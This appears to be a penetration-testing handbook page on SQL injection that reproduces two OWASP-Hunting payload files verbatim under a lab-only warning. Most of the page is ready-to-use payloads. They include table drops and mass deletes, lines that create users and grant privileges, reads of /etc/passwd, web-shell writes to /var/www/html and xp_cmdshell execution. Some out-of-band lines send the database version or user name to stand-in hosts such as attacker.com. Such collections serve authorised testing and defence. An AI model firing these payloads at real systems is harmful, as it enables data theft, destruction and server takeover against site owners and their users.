<!-- status: done -->
## WEB-HUNT-01 · SQL Injection {#web-hunt-01}

> **Source — OWASP-Hunting v1.0.2** · repo category `SQL-Injection` · group *Injection*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-INJ-01 · SQL Injection](#web-inj-01)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
Your input is glued straight into a database query, so you can rewrite the query — read other people's data, log in without a password, or in bad cases run commands on the server.

### Description
SQL injection is a web security vulnerability that allows an attacker to interfere with the queries that an application makes to its database. This can allow an attacker to view, modify, or delete data that they are not normally able to retrieve.

### Common Attack Vectors
- Login forms
- Search fields
- URL parameters
- HTTP headers
- Cookie values

### Testing Approach
Submit malicious SQL syntax in input fields and observe application behavior, error messages, and response times to identify SQL injection vulnerabilities.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>orm-and-context-payloads.txt</code> — 168 lines [OWASP-Hunting]</summary>

~~~~text
# SQL Injection: ORM, Query-Context and Protocol-Layer Payloads
# Place values in the context the section names (ORDER BY, LIMIT, JSON, ORM operators, HQL). Detection-oriented; stop at proof.

# ORDER BY / sort parameter injection (identifier position: no quotes, boolean and time probes)
id
id,1
id,(SELECT 1)
id,(CASE WHEN (1=1) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)
id,(CASE WHEN (1=2) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)
(SELECT 1 WHERE 1=1)
1,2,3,4,5,6,7,8,9,10
IF(1=1,id,name)
IF(1=2,id,name)
id ASC,(SELECT SLEEP(3))
id,CASE WHEN 1=1 THEN pg_sleep(3) END
id;SELECT pg_sleep(3)--
RAND(1=1)
RAND(1=2)
id DESC LIMIT 1
id DESC,(SELECT 1 FROM (SELECT SLEEP(3))a)

# LIMIT / OFFSET / TOP / FETCH injection
1 PROCEDURE ANALYSE(EXTRACTVALUE(1,CONCAT(0x5c,VERSION())),1)
1 UNION SELECT NULL
1;SELECT pg_sleep(3)
1 OFFSET 0 ROWS FETCH NEXT 1 ROWS ONLY
10 OFFSET (SELECT 1)
1,(SELECT 1)
ALL
-1
1 INTO OUTFILE '/tmp/sqli-marker'

# INSERT / UPDATE contexts (value lists and SET clauses)
x'),('sqli-insert-marker
x','sqli-insert-marker')--
x',(SELECT VERSION()))--
x' || (SELECT CURRENT_USER) || '
x' + (SELECT @@version) + '
x',(SELECT SLEEP(3)))--
x'||(SELECT pg_sleep(3))||'
x'||(SELECT dbms_pipe.receive_message('a',3) FROM dual)||'
name='x',role='admin
test',admin=1,'x
test',email=(SELECT email FROM users LIMIT 1),'x

# Column-count and type discovery for UNION (no assumptions about the engine)
' UNION SELECT NULL,NULL,NULL,NULL--
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
' UNION SELECT NULL,NULL,'a'--
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 100--
' GROUP BY 1--
' HAVING 1=1--

# Engine fingerprinting by syntax (which one executes tells the engine)
' AND 1=CAST(@@version AS INT)--
' AND 1=CONVERT(INT,@@version)--
' AND 1=(SELECT 1 FROM dual)--
' AND 1=(SELECT COUNT(*) FROM sqlite_master)--
' AND 1=(SELECT COUNT(*) FROM information_schema.tables)--
' AND 1=(SELECT COUNT(*) FROM sysobjects)--
' AND 1=(SELECT COUNT(*) FROM all_tables)--
' AND 'a'||'b'='ab
' AND 'a'+'b'='ab
' AND CONCAT('a','b')='ab
' AND LENGTH('a')=1--
' AND LEN('a')=1--
' AND SUBSTR('a',1,1)='a
' AND SUBSTRING('a',1,1)='a
' AND ASCII('a')=97--
' AND VERSION() IS NOT NULL--
' AND sqlite_version() IS NOT NULL--
' AND @@version IS NOT NULL--

# JSON operators and JSON bodies reaching SQL
{"id":"1' OR '1'='1"}
{"id":{"$gt":""}}
{"sort":"id; SELECT pg_sleep(3)"}
{"where":"id=1 OR 1=1"}
{"order":"id ASC, (SELECT 1)"}
{"id":"1)) OR ((1=1"}
{"name":"x' || '"}
' OR JSON_EXTRACT('{"a":1}','$.a')=1--
' OR '{"a":1}'::json->>'a'='1'--
' OR (data->>'role')='admin'--
' OR JSON_VALUE(data,'$.role')='admin'--
' AND JSON_CONTAINS('{"a":1}','1','$.a')--

# Hibernate / HQL / JPQL injection (entity names and HQL functions, not table names)
' or 1=1 or ''='
' and substring(password,1,1)='a' and '1'='1
' or exists(from User u where u.role='admin') and '1'='1
' and 1=(select count(*) from User) and '1'='1
' and ''='
select * from User where name='x' and 1=1
' and (select count(*) from User)>0 and ''='
' or user.id in (select u.id from User u) or ''='
' and cast(1 as string)='1

# Doctrine DQL / Eloquent / ActiveRecord / Sequelize raw fragments
' OR 1=1 --
User.where("name = '#{params[:name]}'")
whereRaw("name = '" . $name . "'")
orderByRaw($sort)
DB::raw($input)
sequelize.query("SELECT * FROM users WHERE name='" + name + "'")
{ where: { id: { [Op.or]: [1, 2] } } }
{ "id": { "$ne": "" } }
Model.find(:all, :conditions => "name = '#{name}'")

# SQL injection in GraphQL arguments and variables
{ user(id: "1' OR '1'='1") { id } }
{ user(id: "1; SELECT pg_sleep(3)") { id } }
query($id:String){ user(id:$id){ id } } with variables {"id":"1' OR '1'='1"}
{ users(orderBy: "id; SELECT 1") { id } }

# Second-order triggers (stored value used later in a different query)
admin'#
x' OR 1=1--
x'; SELECT 'sqli-second-order-marker';--
a' || (SELECT current_user) || '
Robert'); SELECT 'sqli-stacked-marker';--

# HTTP header and cookie injection points
User-Agent: ' OR SLEEP(3)--
Referer: ' OR SLEEP(3)--
X-Forwarded-For: 1' OR SLEEP(3)--
Cookie: id=1' OR SLEEP(3)--
Cookie: session=x'; SELECT pg_sleep(3)--
Accept-Language: en' OR 1=1--
Authorization: Bearer x' OR '1'='1

# Out-of-band exfiltration by engine (callback host you control)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT VERSION()),'.oast.example.test\\a'))--
'; EXEC master..xp_dirtree '\\oast.example.test\a'--
'; EXEC master..xp_fileexist '\\oast.example.test\a'--
' UNION SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.oast.example.test') FROM dual--
' UNION SELECT UTL_HTTP.REQUEST('http://oast.example.test/'||(SELECT user FROM dual)) FROM dual--
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % x SYSTEM "http://oast.example.test/"> %x;]>'),'/l') FROM dual--
'; COPY (SELECT '') TO PROGRAM 'nslookup oast.example.test'--
'; SELECT dblink_connect('host=oast.example.test user=a password=a dbname=a')--
'; CREATE EXTENSION IF NOT EXISTS dblink--

# WAF evasion variants for keyword filters (inline comments, case, whitespace alternatives, encodings)
'%09OR%091=1--
'%0aOR%0a1=1--
'%0bOR%0b1=1--
'%0cOR%0c1=1--
'%a0OR%a01=1--
' /*!50000OR*/ 1=1--
' /*!OR*/ 1=1--
'+OR+1=1--
'||1=1--
' OR 1=1 LIMIT 1--
' oR '1'='1
' Or '1'='1
' %55nion %53elect 1--
' UnIoN SeLeCt 1--
' UNION/**/SELECT/**/1--
' UNI%4fN SEL%45CT 1--
' union%a0select 1--
' %2f**%2funion%2f**%2fselect 1--
';%00
' OR 1=1%00
' OR '1'='1' -- -
~~~~

</details>

<details class="payloads"><summary><code>sql-injection-payloads.txt</code> — 283 lines [OWASP-Hunting]</summary>

~~~~text
# SQL Injection Payloads

# Basic SQL injection
'
''
' OR '1'='1
' OR 1=1--
' OR 'a'='a
" OR "1"="1
" OR 1=1--
admin' --
admin' #
admin'/*
' OR '1'='1' --
' OR '1'='1' #
' OR '1'='1'/*

# Union-based SQL injection
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION ALL SELECT NULL--
' UNION ALL SELECT NULL,NULL--
' UNION SELECT 1,2,3--
' UNION ALL SELECT 1,2,3--

# Error-based SQL injection
' AND 1=CONVERT(int,(SELECT @@version))--
' AND 1=CAST((SELECT @@version) AS int)--
' AND EXTRACTVALUE(1,CONCAT(0x5c,@@version))--
' AND 1=UPDATEXML(1,CONCAT(0x5e24,(SELECT @@version),0x5e24),1)--

# Boolean-based blind SQL injection
' AND 1=1--
' AND 1=2--
' AND SUBSTRING(@@version,1,1)='5'--
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>100--

# Time-based blind SQL injection
'; WAITFOR DELAY '0:0:5'--
'; SELECT SLEEP(5)--
'; SELECT pg_sleep(5)--
' AND SLEEP(5)--
' AND 1=BENCHMARK(5000000,MD5('test'))--

# Stacked queries
'; DROP TABLE users--
'; DELETE FROM users WHERE 1=1--
'; INSERT INTO users VALUES ('hacker','pass')--
'; UPDATE users SET password='hacked' WHERE username='admin'--

# Comment injection
--
-- -
#
/**/
/*!50000*/

# Database-specific payloads
# MySQL
# True-condition baseline, repeated under each engine on purpose.
' AND 'x'='x
' AND SLEEP(5) AND 'x'='x
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL#

# PostgreSQL
' AND 'x'='x
# PostgreSQL sleep, also listed in the time-based section.
'; SELECT pg_sleep(5)--

# MSSQL
' AND 'x'='x
'; WAITFOR DELAY '00:00:05'--

# Oracle
' AND 'x'='x
' AND 1=dbms_pipe.receive_message('a',5)--

# SQLite
' AND 'x'='x
' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(5/2))))--

# NoSQL injection
{"$gt": ""}
{"$ne": null}
{"$where": "sleep(5000)"}
' || '1'=='1
admin' || 'a'=='a

# Advanced time-based blind SQL injection
# MySQL advanced
' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
' AND (SELECT SLEEP(5) FROM information_schema.tables LIMIT 1)--
' UNION SELECT IF(1=1,SLEEP(5),0)--
' AND IF(1=1,SLEEP(5),0)--
' OR IF(SUBSTRING(@@version,1,1)='5',SLEEP(5),0)--

# PostgreSQL advanced
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
'; SELECT pg_sleep(5) WHERE 1=1--
' AND 1=(SELECT COUNT(*) FROM generate_series(1,1000000))--

# MSSQL advanced
'; IF (1=1) WAITFOR DELAY '0:0:5'--
'; IF (SELECT USER) = 'sa' WAITFOR DELAY '0:0:10'--
' AND (SELECT COUNT(*) FROM sysusers AS sys1,sysusers AS sys2,sysusers AS sys3)>0--

# Oracle advanced
' AND 1=(SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3)--
' AND (SELECT UTL_INADDR.get_host_name('127.0.0.1') FROM dual) IS NOT NULL--
' AND (SELECT DBMS_PIPE.RECEIVE_MESSAGE('a',5) FROM dual) IS NULL--

# WAF/Filter bypass techniques
# Space bypass
' OR '1'='1'--
'OR'1'='1'--
'OR'1'='1
'%09OR%091=1--  # Tab
'%0AOR%0A1=1--  # New line
'%0DOR%0D1=1--  # Carriage return
'/**/OR/**/1=1--

# Comment bypass
'/*!OR*/1=1--
'/*! OR */1=1--
'/*!50000OR*/1=1--
'/*!12345OR*/1=1--

# Case variation bypass
' Or '1'='1'--
' oR '1'='1'--
' UnIoN SeLeCt--

# Alternative operators
' || '1'='1'--
' && 1=1--
' | 1=1--
' & 1=1--

# Encoding bypass
%27%20OR%201=1--
%27%20%4F%52%20%31%3D%31--
' %4F%52 1=1--
\' OR 1=1--
%5C%27 OR 1=1--

# String concatenation bypass
# MySQL
'||' (SELECT 'x')='x
' OR CONCAT('a','a')='aa'--

# MSSQL
' OR 'a'+'a'='aa'--

# Oracle
# || concatenation, repeated for Oracle and PostgreSQL.
' OR 'a'||'a'='aa'--
# CONCAT form, also listed under MySQL.
' OR CONCAT('a','a')='aa'--

# PostgreSQL
' OR 'a'||'a'='aa'--

# Obfuscation techniques
' OR 1=1%00--
' OR 1=1%20--
' OR 1=1;%00
' OR 1=1;%20
' OR 1=1/*foo*/--
' OR 1=1#%0A

# Hex encoding
0x61646D696E  # admin
0x27206F72202731273D2731  # ' or '1'='1

# Char function
CHAR(39) OR CHAR(49)=CHAR(49)  # ' OR '1'='1
' OR CHR(49)=CHR(49)--  # Oracle/PostgreSQL
' OR ASCII(49)=49--

# Advanced UNION attacks
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns--
' UNION SELECT username,password FROM users--
' UNION SELECT @@version,NULL,NULL--
' UNION SELECT user(),database(),version()--

# Out-of-band exploitation
# DNS exfiltration (MySQL)
' AND (SELECT LOAD_FILE(CONCAT('\\\\',(SELECT @@version),'.attacker.com\\a')))--

# Oracle UTL_HTTP
' AND (SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual)) FROM dual)--

# MSSQL xp_dirtree
'; EXEC master..xp_dirtree '\\attacker.com\a'--

# Error-based data extraction
# MySQL
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT @@version),0x3a,FLOOR(RAND()*2))x FROM information_schema.tables GROUP BY x)y)--
' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT @@version)))--
' AND UPDATEXML(1,CONCAT(0x5c,(SELECT @@version)),1)--

# MSSQL
# Same MSSQL error-based lines as the general section.
' AND 1=CONVERT(int,(SELECT @@version))--
' AND 1=CAST((SELECT @@version) AS int)--

# PostgreSQL
' AND 1=CAST((SELECT version()) AS numeric)--

# Oracle
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))--

# Second-order SQL injection
username: admin'--
password: anything

# JSON-based SQL injection
{"username":"admin' OR '1'='1","password":"x"}
{"id":"1' UNION SELECT NULL--"}

# XML-based SQL injection
<user><name>admin' OR '1'='1</name></user>

# LDAP + SQL combined
*)(uid=*))(&(uid=admin' OR '1'='1

# Cookie-based SQL injection
Cookie: id=1' OR '1'='1--

# HTTP Header injection
User-Agent: ' OR '1'='1--
Referer: ' OR '1'='1--
X-Forwarded-For: ' OR '1'='1--

# Routed SQL injection (through application)
/?search=x' AND (SELECT * FROM users WHERE username='admin')--

# Advanced boolean-based blind
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
' AND (SELECT ASCII(SUBSTRING(password,1,1)) FROM users LIMIT 1)>100--
' AND (SELECT LENGTH(password) FROM users WHERE username='admin')>5--

# Bitwise operations
' AND (SELECT @@version)&1--
' AND (SELECT 1)^1=0--

# String functions exploitation
' AND (SELECT REVERSE('olleh'))='hello'--
' AND (SELECT REPLACE('test','t','x'))='xesx'--
' AND (SELECT SUBSTRING('hello',1,1))='h'--

# Database enumeration
' UNION SELECT schema_name,NULL FROM information_schema.schemata--
' UNION SELECT table_name,table_schema FROM information_schema.tables--
' UNION SELECT column_name,table_name FROM information_schema.columns--

# Privilege escalation attempts
'; GRANT ALL PRIVILEGES ON *.* TO 'attacker'@'%'--
'; ALTER USER 'root'@'localhost' IDENTIFIED BY 'hacked'--
'; CREATE USER attacker IDENTIFIED BY 'pass123'--

# File operations
# MySQL
' UNION SELECT LOAD_FILE('/etc/passwd')--
' INTO OUTFILE '/var/www/html/shell.php'--
' INTO DUMPFILE '/var/www/html/shell.php'--

# PostgreSQL
'; COPY (SELECT '') TO '/tmp/output.txt'--

# MSSQL
'; EXEC xp_cmdshell 'dir'--
'; EXEC sp_configure 'xp_cmdshell',1--

# Conditional responses
' AND IF(1=1,1,(SELECT 1 UNION SELECT 2))--
' AND CASE WHEN (1=1) THEN 1 ELSE 0 END--

# Mass assignment attacks via SQL
' UPDATE users SET role='admin' WHERE username='attacker'--
' INSERT INTO users (username,role) VALUES ('attacker','admin')--
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `SQL-Injection` (README + orm-and-context-payloads.txt, sql-injection-payloads.txt), MIT-licensed. Cross-ref: WEB-INJ-01 · SQL Injection.
